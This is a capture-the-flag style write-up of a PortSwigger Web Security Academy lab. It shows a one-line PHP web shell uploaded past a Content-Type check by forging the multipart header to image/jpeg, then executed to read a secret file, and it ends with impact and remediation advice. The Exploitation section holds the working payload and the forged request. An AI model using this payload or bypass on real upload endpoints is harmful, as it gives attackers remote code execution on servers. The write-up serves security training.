# Web Shell Upload via Content-Type Restriction Bypass

- **Lab:** Web shell upload via Content-Type restriction bypass
- **Platform:** PortSwigger Web Security Academy
- **Category:** File Upload (OWASP A04:2021, Insecure Design; CWE-434, Unrestricted Upload of File with Dangerous Type), remote code execution
- **Difficulty:** Apprentice
- **Tool:** Burp Suite (Repeater)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass

## Environment & Scope

Isolated training lab on PortSwigger's Web Security Academy. Each lab runs on a dedicated, disposable instance tied to my own account. No third-party or production systems were involved.

## Objective

The account page has an avatar upload that restricts files by the `Content-Type` header in the multipart request, claiming to accept only `image/jpeg` and `image/png`. That check trusts a value the client sets, not the actual bytes of the file, so setting the header to an allowed type smuggles a PHP web shell past it. The upload directory executes PHP. The goal is to upload a shell, read `/home/carlos/secret`, and submit the value.

## Reconnaissance

Logged in as `wiener:peter` and opened "My account", which offers an avatar upload. Uploading a PHP web shell directly was rejected:

```
Sorry, file type application/octet-stream is not allowed. Only image/jpeg and image/png are allowed.
```

The server is reading the `Content-Type` that the browser attached to the file part (`application/octet-stream` for a `.php`) and rejecting anything that is not an image type. That value is supplied by the client and travels in the request, so it can be changed. The server never inspects the file's real content.

## Exploitation

### Step 1: Craft the web shell

A one-line PHP web shell, `exploit.php`:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

### Step 2: Forge the Content-Type

I captured the upload (`POST /my-account/avatar`) in Burp and sent it to Repeater. In the multipart body, the avatar part carried:

```
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: application/octet-stream

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

I changed `Content-Type: application/octet-stream` to `Content-Type: image/jpeg`, leaving the PHP payload as the part's body. A practical note: when editing a multipart body by hand, the file part must still hold the PHP between its `Content-Type` header and the next boundary. An empty body uploads a 0 byte file that is stored but does nothing when requested.

On send, the server accepted it:

```
The file avatars/exploit.php has been uploaded.
```

### Step 3: Execute the shell and read the secret

I requested the uploaded file directly:

```
GET /files/avatars/exploit.php
```

The server executed the PHP and returned the secret:

```
vsWOAJRfN37iUXNOBSdGge0YbjI6wmqH
```

That is `/home/carlos/secret`. Submitting it solved the lab. The value is from a disposable lab instance.

## Impact

The only control on the upload was a `Content-Type` header that the client sets and can change at will. The server never looked at the actual file, so a PHP web shell labelled `image/jpeg` was stored in a directory that runs PHP and executed on request. As with any web shell, this is full remote code execution: read any file the web user can reach, run operating-system commands, and take over the host. A cosmetic profile avatar became code execution because the type check trusted the attacker's own label for the file.

## Remediation

- **Do not trust the client-supplied `Content-Type`.** Validate the real file content (for example the magic bytes) against an allowlist of expected image types, and reject anything else. This is the root-cause fix.
- **Store uploads under a server-generated name with a safe extension, and serve them from a location that does not execute code** (a separate domain or object store, or a directory with no PHP handler), so even a smuggled script is delivered as static bytes and never run.
- **Enforce size and type limits and never trust the client filename,** as defence in depth behind the two controls above.

## Key takeaway

The `Content-Type` in a multipart upload is set by the client, so a server that decides whether a file is an image by reading that header is trusting the attacker to describe their own payload. Changing `application/octet-stream` to `image/jpeg` walked a PHP web shell past the check and into an executable directory, which is remote code execution. Validate the file's actual content, not the header that came with it, and serve uploads from somewhere they cannot run.
